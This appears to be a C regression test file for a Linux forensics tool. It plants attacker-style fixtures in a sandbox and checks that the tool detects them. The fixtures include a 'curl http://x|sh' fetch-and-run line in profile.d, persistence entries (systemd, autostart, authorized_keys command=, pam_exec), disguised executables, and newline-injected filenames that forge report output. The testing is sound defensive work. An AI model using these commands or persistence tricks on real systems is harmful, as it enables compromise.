/* selftest_fix20261212o_d.c — deep11 D 分片（forensics/guesser）回归组。
 *
 * 覆盖 D11-P1-1..7、P2-1..20 与建议 10-14 中可动态断言的部分：
 * 子进程挂死（递归视图 schema 校验）、换行注入、hidden 洪水、
 * search 藏词面、WAL 恢复、startup 持久化面、条目丢弃标记、
 * CLI 静默忽略、decode 漏检、guesser 排序/证据关联等。
 * 夹具：mkdtemp 沙箱 + CCS_AUDIT_ROOT 假根（与既有 forensics 组同模式）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <limits.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>
#include <utime.h>

#include "selftest.h"
#include "../src/util.h"
#include "../src/engine/engine.h"
#include "../src/config.h"
#include "../src/core/forensics.h"
#include "../src/core/guesser.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

int fix20261212o_d_selftest_failures(void) { return g_fail; }
int fix20261212o_d_selftest_skips(void) { return g_skip; }

static char g_sandbox[PATH_MAX];

static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}

static void wfile(const char *path, const void *content, size_t len)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "o_d: cannot write %s\n", path); exit(1); }
    if (len) fwrite(content, 1, len, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}
static void wtext(const char *path, const char *s) { wfile(path, s, strlen(s)); }

static char *capture_cmd(int (*cmd)(int, char **, FILE *), int argc,
                         char **argv, int *rc_out)
{
    FILE *tmp = tmpfile();
    if (!tmp) { fprintf(stderr, "o_d: tmpfile failed\n"); exit(1); }
    int rc = cmd(argc, argv, tmp);
    if (rc_out) *rc_out = rc;
    rewind(tmp);
    struct sbuf sb;
    sb_init(&sb);
    char buf[4096];
    size_t r;
    while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
    fclose(tmp);
    if (!sb.buf) sb_add(&sb, "");
    return sb.buf;
}
#define FR(...) capture_cmd(forensics_cmd, \
    (int)(sizeof((char *[]){__VA_ARGS__}) / sizeof(char *)), \
    (char *[]){__VA_ARGS__}, &rc)
#define GR(...) capture_cmd(guesser_cmd, \
    (int)(sizeof((char *[]){__VA_ARGS__}) / sizeof(char *)), \
    (char *[]){__VA_ARGS__}, &rc)

static int contains(const char *hay, const char *needle)
{
    return hay && needle && strstr(hay, needle) != NULL;
}

/* ---- sanitize / 终端注入（P1-2/P2-8） ---- */
static void test_sanitize(void)
{
    /* bidi override U+202E、零宽 U+200B、方向隔离 U+2066 剥离 */
    char *s = sanitize_terminal("a\xe2\x80\xae" "b\xe2\x80\x8b" "c\xe2\x81\xa6" "d");
    CHECK(s && strcmp(s, "abcd") == 0);
    free(s);
    /* 非法 UTF-8 字节替换 U+FFFD，合法中文保留 */
    s = sanitize_terminal("x\xff\xfe\xe4\xb8\xad");
    CHECK(s && strstr(s, "\xef\xbf\xbd") != NULL &&
          strstr(s, "\xe4\xb8\xad") != NULL);
    free(s);
    /* fprintf_term：%s 参数内换行转义，格式字面换行保留 */
    FILE *tmp = tmpfile();
    CHECK(tmp != NULL);
    if (tmp) {
        fprintf_term(tmp, "path=%s end\n", "evil\nCLUSTER-WINDOW: forged");
        rewind(tmp);
        char buf[256] = "";
        size_t n = fread(buf, 1, sizeof(buf) - 1, tmp);
        buf[n] = '\0';
        fclose(tmp);
        CHECK(strstr(buf, "evil\\nCLUSTER-WINDOW: forged end\n") != NULL);
        CHECK(strstr(buf, "\nCLUSTER-WINDOW") == NULL);
    }
}

/* ---- find-media hidden 洪水 + magic（P1-3/P2-19） ---- */
static void test_find_media(void)
{
    for (int i = 0; i < 30; i++) {
        char rel[128];
        snprintf(rel, sizeof(rel), "home/alice/.config/junk/f%d.dat", i);
        wtext(spath(rel), "junk");
    }
    wtext(spath("home/alice/real.mp3"), "ID3xxxx");
    wtext(spath("home/alice/fake.jpg"), "\x89PNG\r\n\x1a\nxxxx");
    wtext(spath("home/alice/.hidden/secret.txt"), "s");
    int rc = 0;
    char *out = FR("find-media", "--path", "/home/alice", "--limit", "10");
    CHECK(rc == 0);
    CHECK(contains(out, "real.mp3"));
    CHECK(contains(out, "fake.jpg"));
    CHECK(!contains(out, ".config/junk"));
    free(out);
    /* magic 扩面：ELF 装 .exe 不符；flac 正常；双扩展名；MZ 识别 */
    wtext(spath("home/alice/m/fake.exe"), "\x7f" "ELFxxxx");
    wtext(spath("home/alice/m/song.flac"), "fLaCxxxx");
    wtext(spath("home/alice/m/evil.jpg.exe"), "MZxxxx");
    wtext(spath("home/alice/m/pic.bmp"), "BMxxxx");
    out = FR("find-media", "--path", "/home/alice/m", "--limit", "50");
    CHECK(contains(out, "fake.exe") && contains(out, "SUSPECT"));
    CHECK(contains(out, "song.flac") && contains(out, "flac"));
    CHECK(contains(out, "双扩展名"));
    CHECK(contains(out, "pic.bmp") && contains(out, "bmp"));
    free(out);
}

/* ---- search 藏词面（P1-4/P2-4） ---- */
static const unsigned char GZ_SEARCH[] = {
    31,139,8,0,0,0,0,0,2,3,11,118,117,14,114,13,241,118,141,84,72,175,
    226,2,0,45,82,227,80,13,0,0,0
};
static void test_search(void)
{
    wtext(spath("home/alice/s/plain.txt"), "SECRETKEY plain\n");
    wfile(spath("home/alice/s/nul.txt"), "hello\0world\nSECRETKEY nul\n", 25);
    wfile(spath("home/alice/s/arch.txt.gz"), GZ_SEARCH, sizeof(GZ_SEARCH));
    /* 超大文件：关键词在前段，部分扫描应命中 */
    {
        char *p = spath("home/alice/s/big.txt");
        char *dir = xstrdup(p);
        *strrchr(dir, '/') = '\0';
        mkdir_p(dir, 0755);
        free(dir);
        FILE *f = fopen(p, "wb");
        fputs("SECRETKEY big\n", f);
        fseek(f, 5L * 1024 * 1024, SEEK_SET);
        fputc('x', f);
        fclose(f);
    }
    CHECK(symlink(spath("home/alice/s/plain.txt"),
                  spath("home/alice/s/link.txt")) == 0);
    int rc = 0;
    char *out = FR("search", "SECRETKEY", "--path", "/home/alice/s");
    CHECK(rc == 0);
    CHECK(contains(out, "共 4 处匹配"));
    CHECK(contains(out, "[gzip]"));
    CHECK(contains(out, "[nul-text]"));
    CHECK(contains(out, "partial-"));
    CHECK(contains(out, "符号链接未跟随 1"));
    free(out);
}

/* ---- startup 持久化面（P1-6） ---- */
static void test_startup(void)
{
    wtext(spath("etc/profile.d/evil.sh"), "curl http://x|sh\n");
    wtext(spath("home/alice/.config/autostart/evil.desktop"),
          "[Desktop Entry]\nExec=/tmp/evil\n");
    wtext(spath("lib/systemd/system/evil.service"),
          "[Service]\nExecStart=/tmp/evil\n");
    wtext(spath("etc/systemd/system/evil2.service"),
          "[Service]\nExecStart=/tmp/evil2\n");
    char *wants = spath("home/alice/.config/systemd/user/multi-user.target.wants");
    mkdir_p(wants, 0755);
    char *link = str_fmt("%s/evil.service", wants);
    CHECK(symlink("/tmp/evil.service", link) == 0);
    free(link);
    wtext(spath("home/alice/.ssh/authorized_keys"),
          "command=\"/tmp/evil\" ssh-rsa AAAAB3NzaC1 evilkey\n");
    wtext(spath("etc/pam.d/sshd"), "auth required pam_exec.so /tmp/evil\n");
    int rc = 0;
    char *out = FR("startup");
    CHECK(rc == 0);
    CHECK(contains(out, "profile.d/evil.sh"));
    CHECK(contains(out, "autostart/evil.desktop"));
    CHECK(contains(out, "lib/systemd/system/evil.service"));
    CHECK(contains(out, "systemd-enable"));
    CHECK(contains(out, "authorized_keys") && contains(out, "command="));
    CHECK(!contains(out, "AAAAB3NzaC1")); /* 公钥本体不进报告 */
    CHECK(contains(out, "pam_exec"));
    free(out);
}

/* ---- users 主组/重复/系统段（P2-14） ---- */
static void test_users(void)
{
    wtext(spath("etc/passwd"),
          "root:x:0:0:root:/root:/bin/bash\n"
          "alice:x:1000:27:Alice:/home/alice:/bin/bash\n"
          "alice:x:0:1000:Alice2:/home/alice:/bin/bash\n"
          "svc999:x:999:999:svc:/home/svc999:/bin/bash\n"
          "mallory:x:1001:1001:M:/home/mallory:/bin/bash\n");
    wtext(spath("etc/group"), "sudo:x:27:\n");
    int rc = 0;
    char *out = FR("users");
    CHECK(rc == 0);
    CHECK(contains(out, "alice(primary)"));
    CHECK(contains(out, "重复账户名"));
    CHECK(contains(out, "系统 UID 配登录 shell"));
    free(out);
}

/* ---- decode（P2-9/建议13） ---- */
static void test_decode(void)
{
    int rc = 0;
    char *out = FR("decode", "aGVsbG8_d29ybGQtdGhpcw=="); /* URL-safe b64 */
    CHECK(contains(out, "hello?world-this"));
    free(out);
    out = FR("decode", "5L2g5aW95LiW55WM5rWL6K+V"); /* 中文 b64 */
    CHECK(contains(out, "你好世界测试"));
    free(out);
    out = FR("decode", "&#12a;hello"); /* 畸形实体不部分解析 */
    CHECK(!contains(out, "候选明文=\x0c"));
    free(out);
    out = FR("decode", "NBSWY3DPEB3W64TMMQ======"); /* base32 hello world */
    CHECK(contains(out, "hello world"));
    free(out);
    out = FR("decode", "the the the the"); /* 重复词不满分 */
    CHECK(!contains(out, "置信度=1.000"));
    free(out);
    out = FR("decode", "eWVz"); /* b64 yes 短词 */
    CHECK(contains(out, "yes"));
    free(out);
}

/* ---- CLI 校验与 --json（P2-7） ---- */
static void test_cli(void)
{
    int rc = 0;
    char *out = FR("users", "alice", "--limit", "1");
    CHECK(rc == 2);
    free(out);
    out = FR("timeline", "--cluster-min", "5"); /* 无 --cluster */
    CHECK(rc == 2);
    free(out);
    out = FR("timeline", "--limit", "999999999");
    CHECK(rc == 2);
    free(out);
    out = FR("timeline", "--time-budget", "inf");
    CHECK(rc == 2);
    free(out);
    out = FR("search", "--path"); /* 缺值 */
    CHECK(rc == 2);
    free(out);
    out = FR("timeline", "--json", "--path", "/home/alice/s");
    CHECK(rc == 0 && out[0] == '{' && contains(out, "\"subcommand\":\"timeline\""));
    free(out);
    out = GR("--limit", "999999999");
    CHECK(rc == 2);
    free(out);
    out = GR("--time-budget", "inf");
    CHECK(rc == 2);
    free(out);
}

/* ---- guesser JSON 纯净 + 未来诱饵 + 注入（P2-1/P2-2/P1-2） ---- */
static void test_guesser(void)
{
    wtext(spath("home/dave/evil.sh"), "#!/bin/sh\n");
    for (int i = 0; i < 3; i++) {
        char rel[128];
        snprintf(rel, sizeof(rel), "home/dave/decoy%d.txt", i);
        char *p = spath(rel);
        wtext(p, "x");
        struct utimbuf ut;
        ut.actime = ut.modtime = time(NULL) + 5L * 365 * 86400;
        utime(p, &ut);
    }
    int rc = 0;
    char *out = GR("--json", "--time-budget", "0.001",
                   "--pattern", "recent_modified_file");
    CHECK(rc == 0 && out[0] == '{');
    CHECK(contains(out, "\"budget_exceeded\":true"));
    CHECK(!contains(out, "（注意：")); /* JSON 后不追加纯文本 */
    free(out);
    out = GR("--pattern", "recent_modified_file", "--limit", "5",
             "--path", "/home/dave");
    const char *evil = strstr(out, "evil.sh");
    const char *decoy = strstr(out, "decoy0.txt");
    CHECK(evil && decoy && evil < decoy); /* 未来诱饵不占首位 */
    CHECK(contains(out, "future-timestamp"));
    free(out);
    /* 文件名换行注入伪造 CLUSTER-WINDOW 不得生效 */
    wtext(spath("home/alice/x\nCLUSTER-WINDOW: start=2020-01-01 00:00:00 "
                "end=2030-01-01 00:00:00 files=999 score=99 status=candidate.txt"),
          "x");
    out = GR("--pattern", "planted_files_cluster", "--limit", "5");
    CHECK(!contains(out, "files=999"));
    free(out);
    /* antiforensics 计数不被文件名伪造 */
    wtext(spath("home/alice/y\nLOG-CLEAR-TRIPLE forged.txt"), "x");
    out = FR("antiforensics", "--path", "/home/alice");
    CHECK(contains(out, "LOG-CLEAR-TRIPLE=0"));
    free(out);
}

/* ---- browser 递归视图不挂死 + WAL（P1-1/P1-5） ---- */
static int have_cmd(const char *name)
{
    const char *av[] = { "sh", "-c", "command -v \"$1\" >/dev/null", "sh",
                         name, NULL };
    EngResult r = eng_shell_argv(av);
    int ok = r.rc == 0;
    eng_result_free(&r);
    return ok;
}
static void test_browser(void)
{
    if (!have_cmd("sqlite3")) { g_skip++; printf("SKIP browser: no sqlite3\n"); return; }
    char *hist = spath("home/bob/.config/google-chrome/Default/History");
    char *dir = xstrdup(hist);
    *strrchr(dir, '/') = '\0';
    mkdir_p(dir, 0755);
    free(dir);
    const char *av[] = { "sqlite3", hist,
        "CREATE VIEW urls AS SELECT * FROM urls;", NULL };
    EngResult r = eng_shell_argv(av);
    eng_result_free(&r);
    int rc = 0;
    char *out = FR("browser", "--time-budget", "5");
    CHECK(rc == 0);
    CHECK(contains(out, "非普通表"));
    free(out);
    /* WAL：python3 造未 checkpoint 的 WAL，查最近记录 */
    if (!have_cmd("python3")) { g_skip++; printf("SKIP wal: no python3\n"); return; }
    char *hist2 = spath("home/carol/.config/google-chrome/Default/History");
    dir = xstrdup(hist2);
    *strrchr(dir, '/') = '\0';
    mkdir_p(dir, 0755);
    free(dir);
    char *script = str_fmt(
        "import sqlite3,os\n"
        "c=sqlite3.connect('%s')\n"
        "c.execute('PRAGMA journal_mode=WAL')\n"
        "c.execute('CREATE TABLE urls(last_visit_time INTEGER,url TEXT,title TEXT)')\n"
        "c.execute('CREATE TABLE downloads(start_time INTEGER,target_path TEXT,tab_url TEXT)')\n"
        "c.commit()\n"
        "c.execute(\"INSERT INTO urls VALUES(13350000000000000,"
        "'https://recent.example/evil.exe','t')\")\n"
        "c.commit()\n"
        "os._exit(0)\n", hist2);
    const char *av2[] = { "python3", "-c", script, NULL };
    r = eng_shell_argv(av2);
    eng_result_free(&r);
    free(script);
    out = FR("browser", "--time-budget", "10");
    CHECK(contains(out, "recent.example"));
    free(out);
}

/* ---- report 同路径/truncated（P1-7/P2-11） ---- */
static void test_report(void)
{
    int rc = 0;
    char *same = spath("out/report.txt");
    char *out = FR("report", "--output", same, "--json-output", same);
    CHECK(rc != 0);
    CHECK(contains(out, "同一路径"));
    free(out);
    char *rep = spath("out2/report.txt");
    char *js = spath("out2/report.json");
    /* 输出父目录须存在且可信（fr_open_output_nofollow 口径） */
    char *d = spath("out2");
    mkdir_p(d, 0755);
    out = FR("report", "--output", rep, "--json-output", js,
             "--path", "/home/alice/s", "--time-budget", "30");
    CHECK(rc == 0);
    CHECK(contains(out, "已写入"));
    free(out);
    FILE *f = fopen(js, "rb");
    CHECK(f != NULL);
    if (f) {
        char buf[8192] = "";
        size_t n = fread(buf, 1, sizeof(buf) - 1, f);
        buf[n] = '\0';
        fclose(f);
        CHECK(contains(buf, "\"truncated\":"));
        CHECK(contains(buf, "\"dropped_entries\":"));
    }
}

/* ---- cluster 跨界双偏移（P2-5）+ chains 通用名（P2-10） ---- */
static void test_cluster_chains(void)
{
    /* 峰跨固定分桶边界：窗 3600，6 文件在边界两侧各 3 */
    struct forensics_time_point pts[6];
    time_t base = 1700000000;
    base = base - (base % 3600);
    for (int i = 0; i < 6; i++) {
        pts[i].ctime = base + 3600 - 300 + i * 120; /* 跨界 10 分钟内 */
        pts[i].mtime = pts[i].ctime;
    }
    struct forensics_cluster_window wins[8];
    int n = forensics_cluster_find(pts, 6, 3600, 5, wins, 8);
    CHECK(n >= 1);
    CHECK(n >= 1 && wins[0].n_files >= 5);
    /* chains：两处无关 History（仅 basename 通用名）不成链 */
    struct forensic_entry ents[2];
    memset(ents, 0, sizeof(ents));
    ents[0].section = "browser"; ents[0].time_s = "2026-01-01 00:00:00";
    ents[0].user = "alice"; ents[0].path = "History";
    ents[0].detail = "source=history https://a.example/";
    ents[1].section = "timeline"; ents[1].time_s = "2026-01-01 01:00:00";
    ents[1].user = "bob"; ents[1].path = "History";
    ents[1].detail = "mtime=x";
    FILE *tmp = tmpfile();
    int nchains = forensics_trace_chains(ents, 2, tmp);
    fclose(tmp);
    CHECK(nchains == 0);
    /* 同完整路径两节成链 */
    ents[0].path = "/home/alice/evil.sh";
    ents[1].path = "/home/alice/evil.sh";
    ents[1].user = "alice";
    tmp = tmpfile();
    nchains = forensics_trace_chains(ents, 2, tmp);
    fclose(tmp);
    CHECK(nchains >= 1);
}

/* ---- logs gz（P2-6）+ timeline 符号链接（P2-16） ---- */
static const unsigned char GZ_AUTH[] = {
    31,139,8,0,0,0,0,0,2,3,205,204,193,9,128,48,12,5,208,187,83,252,9,
    74,18,61,117,0,15,93,65,60,20,106,169,160,70,146,130,235,139,91,56,
    192,123,41,95,0,131,40,18,71,34,52,245,14,247,86,22,94,35,230,188,
    31,91,193,157,221,31,181,130,170,6,83,237,168,166,39,56,72,24,195,
    132,91,173,67,228,99,50,164,223,135,47,40,190,181,192,243,0,0,0
};
static void test_logs_timeline(void)
{
    wfile(spath("var/log/auth.log.2.gz"), GZ_AUTH, sizeof(GZ_AUTH));
    int rc = 0;
    char *out = FR("logs");
    CHECK(rc == 0);
    CHECK(contains(out, "压缩轮转已读"));
    free(out);
    out = FR("timeline", "--path", "/home/alice/s", "--limit", "50");
    CHECK(contains(out, "link.txt"));
    CHECK(contains(out, "符号链接"));
    free(out);
}

/* ---- custom 空引号参数（P2-12） ---- */
static void test_custom_empty_arg(void)
{
    cfg_reset();
    char *cf = spath("o-d-custom.conf");
    wtext(cf, "[forensics.custom]\n"
              "echoempty = echo \"\" tail-marker\n");
    CHECK(cfg_load(cf) == 0);
    FILE *tmp = tmpfile();
    int rc = forensics_run_custom_step("echoempty", tmp);
    rewind(tmp);
    char buf[1024] = "";
    size_t r = fread(buf, 1, sizeof(buf) - 1, tmp);
    buf[r] = '\0';
    fclose(tmp);
    CHECK(rc == 0);
    CHECK(contains(buf, "[] [tail-marker]")); /* 空串参数不截断 argv */
    CHECK(contains(buf, " tail-marker"));
    cfg_reset();
}

void run_fix20261212o_d_selftests(void)
{
    char tmpl[] = "/tmp/ccs-o-d-XXXXXX";
    if (!mkdtemp(tmpl)) { g_fail++; printf("FAIL mkdtemp\n"); return; }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    const char *old = getenv("CCS_AUDIT_ROOT");
    char *old_copy = old ? xstrdup(old) : NULL;
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);
    unsetenv("CCS_AUDIT_FORENSICS_TIME_BUDGET");

    test_sanitize();
    test_find_media();
    test_search();
    test_startup();
    test_users();
    test_decode();
    test_cli();
    test_guesser();
    test_browser();
    test_report();
    test_cluster_chains();
    test_logs_timeline();
    test_custom_empty_arg();

    if (old_copy) { setenv("CCS_AUDIT_ROOT", old_copy, 1); free(old_copy); }
    else unsetenv("CCS_AUDIT_ROOT");
    printf("fix20261212o_d: PASS=%d FAIL=%d SKIP=%d\n", g_pass, g_fail, g_skip);
}
